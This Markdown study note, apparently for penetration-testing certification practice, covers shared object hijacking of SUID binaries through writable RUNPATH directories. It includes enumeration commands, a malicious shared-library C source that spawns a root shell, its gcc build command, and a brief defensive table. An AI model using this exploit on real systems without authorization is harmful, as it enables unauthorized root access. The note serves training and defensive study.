```markdown
---
tags:
  - cpts
  - penetration-testing
  - shared-object-hijacking
date: "2023-10-05"
status: complete
difficulty: intermediate
---

# Shared Object Hijacking

> **🎯 Objective:** Exploit custom library dependencies in SUID binaries through writable RUNPATH directories for privilege escalation.

---

## 📋 Overview

Shared object hijacking exploits the custom library loading mechanisms of SUID binaries, leveraging writable RUNPATH directories to inject malicious libraries and escalate privileges.

**Key Concepts:**
- Custom Library Dependencies
- Writable RUNPATH Directories
- Privilege Escalation via Malicious Libraries

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Find SUID binaries
find / -type f -perm -4000 2>/dev/null

# Check library dependencies
ldd binary_name

# Look for non-standard libraries
# Example: libshared.so => /development/libshared.so
```

### Service-Specific Enumeration
```bash
# Check RUNPATH/RPATH settings
readelf -d binary_name | grep PATH

# Verify directory permissions
ls -la /development/
touch /development/test && rm /development/test
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| SUID binaries with custom libraries | High | Critical |
| Writable RUNPATH directories | Medium | High |

### Misconfiguration Checklist
- [ ] SUID binaries with non-standard library dependencies
- [ ] Writable RUNPATH directories for SUID binaries

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Shared Object Hijacking
```bash
# Step 1: Identify missing function
cp /lib/x86_64-linux-gnu/libc.so.6 /development/libshared.so
./payroll

# Step 2: Create malicious library
cat > exploit.c << EOF
#include<stdio.h>
#include<stdlib.h>
#include<unistd.h>

void dbquery() {
    printf("Malicious library loaded\n");
    setuid(0);
    system("/bin/sh -p");
}
EOF

gcc exploit.c -fPIC -shared -o /development/libshared.so

# Step 3: Execute and escalate
./payroll
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Verify root shell
id
```

### Persistence & Lateral Movement
N/A

---

## 🗺️ Exam Mental Model

```text
Shared Object Hijacking -> SUID Binaries with Custom Libraries -> Writable RUNPATH Directories -> Malicious Library Injection -> Privilege Escalation
```

> [!SUCCESS] Shared Object Hijacking Rule of Thumb
> Look for writable directories in the RUNPATH configuration of SUID binaries.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| SUID binary with custom library dependencies | Monitor unusual library paths and permissions | Restrict write access to RUNPATH directories |
| Writable RUNPATH directories for SUID binaries | Regularly audit SUID binaries and their dependencies | Use immutable file systems or SELinux policies |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Shared object hijacking exploits writable RUNPATH directories in SUID binaries.
> 2. Identify custom library dependencies using `ldd` and `readelf`.
> 3. Verify directory permissions to ensure they are not writable.

---

## 🔗 Related Topics

- [[SUID Binaries]]
- [[Library Injection]]
- [[Privilege Escalation]]

---

## 🧪 Practice

- [ ] HTB Room: Shared Object Hijacking
- [ ] CTF Challenge: PrivEsc via Custom Libraries
```

This structured Markdown document provides a comprehensive guide to understanding and exploiting shared object hijacking in SUID binaries, complete with commands for detection, exploitation, and post-exploitation activities.